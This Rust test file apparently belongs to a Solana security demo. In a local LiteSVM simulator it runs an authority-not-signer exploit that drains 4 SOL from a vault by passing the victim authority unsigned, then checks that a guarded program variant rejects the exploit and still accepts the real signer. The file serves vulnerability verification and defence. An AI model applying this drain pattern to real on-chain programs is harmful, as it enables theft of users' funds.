//! Cockroach Solana demo: authority-not-signer drain, executed in
//! LiteSVM locally. L3 only if exploit passes on the vulnerable
//! program AND fails on the guarded variant. Never mainnet.
use litesvm::LiteSVM;
use solana_account::Account;
use solana_address::Address as Pubkey;
use solana_instruction::{AccountMeta, Instruction};
use solana_keypair::Keypair;
use solana_signer::Signer;
use solana_transaction::Transaction;

const VAULT_LAMPORTS: u64 = 5_000_000_000;
const DRAIN: u64 = 4_000_000_000;

fn run_exploit(program_so: &[u8]) -> (bool, i64) { run(program_so, false) }

fn run(program_so: &[u8], authority_signs: bool) -> (bool, i64) {
    let mut svm = LiteSVM::new();
    let program_id = Pubkey::new_unique();
    svm.add_program(program_id, program_so);

    let attacker = Keypair::new();
    let victim_authority = Keypair::new(); // never signs the exploit
    let vault = Pubkey::new_unique();
    svm.airdrop(&attacker.pubkey(), 10_000_000_000).unwrap();
    // Vault: program-owned, funded, authority = victim.
    let mut data = vec![0u8; 32];
    data[..32].copy_from_slice(victim_authority.pubkey().as_ref());
    svm.set_account(
        vault,
        Account {
            lamports: VAULT_LAMPORTS,
            data,
            owner: program_id,
            executable: false,
            rent_epoch: 0,
        },
    )
    .unwrap();

    let before = svm.get_balance(&attacker.pubkey()).unwrap_or(0) as i64;
    let mut ix_data = vec![1u8]; // withdraw
    ix_data.extend_from_slice(&DRAIN.to_le_bytes());
    let ix = Instruction {
        program_id,
        accounts: vec![
            AccountMeta::new(vault, false),
            // Victim authority passed but NOT signing: the bug.
            AccountMeta::new_readonly(
                victim_authority.pubkey(), authority_signs),
            AccountMeta::new(attacker.pubkey(), true),
        ],
        data: ix_data,
    };
    let signers: Vec<&Keypair> = if authority_signs {
        vec![&attacker, &victim_authority]
    } else {
        vec![&attacker]
    };
    let tx = Transaction::new_signed_with_payer(
        &[ix],
        Some(&attacker.pubkey()),
        &signers,
        svm.latest_blockhash(),
    );
    let ok = svm.send_transaction(tx).is_ok();
    let after = svm.get_balance(&attacker.pubkey()).unwrap_or(0) as i64;
    (ok, after - before)
}

#[test]
fn exploit_passes_on_vulnerable() {
    let so = include_bytes!("../../program/target/deploy/vulnerable.so");
    let (ok, delta) = run_exploit(so);
    println!("vulnerable: ok={ok} attacker_delta={delta}");
    assert!(ok, "exploit instruction failed on vulnerable program");
    assert!(delta >= DRAIN as i64 - 10_000, "delta {delta}");
}

#[test]
fn exploit_fails_on_guarded() {
    let so = include_bytes!("../../program/target/deploy/guarded.so");
    let (ok, delta) = run_exploit(so);
    println!("guarded: ok={ok} attacker_delta={delta}");
    assert!(!ok, "guarded variant accepted unsigned authority");
    assert!(delta < 0, "guarded variant paid out: delta {delta}");
}

#[test]
fn guarded_accepts_legitimate_signer() {
    // Positive control: guarded variant is not just broken — the
    // real authority signing withdraws successfully.
    let so = include_bytes!("../../program/target/deploy/guarded.so");
    let (ok, delta) = run(so, true);
    println!("guarded+signer: ok={ok} attacker_delta={delta}");
    assert!(ok, "guarded variant rejected legitimate signer");
    assert!(delta >= DRAIN as i64 - 10_000, "delta {delta}");
}
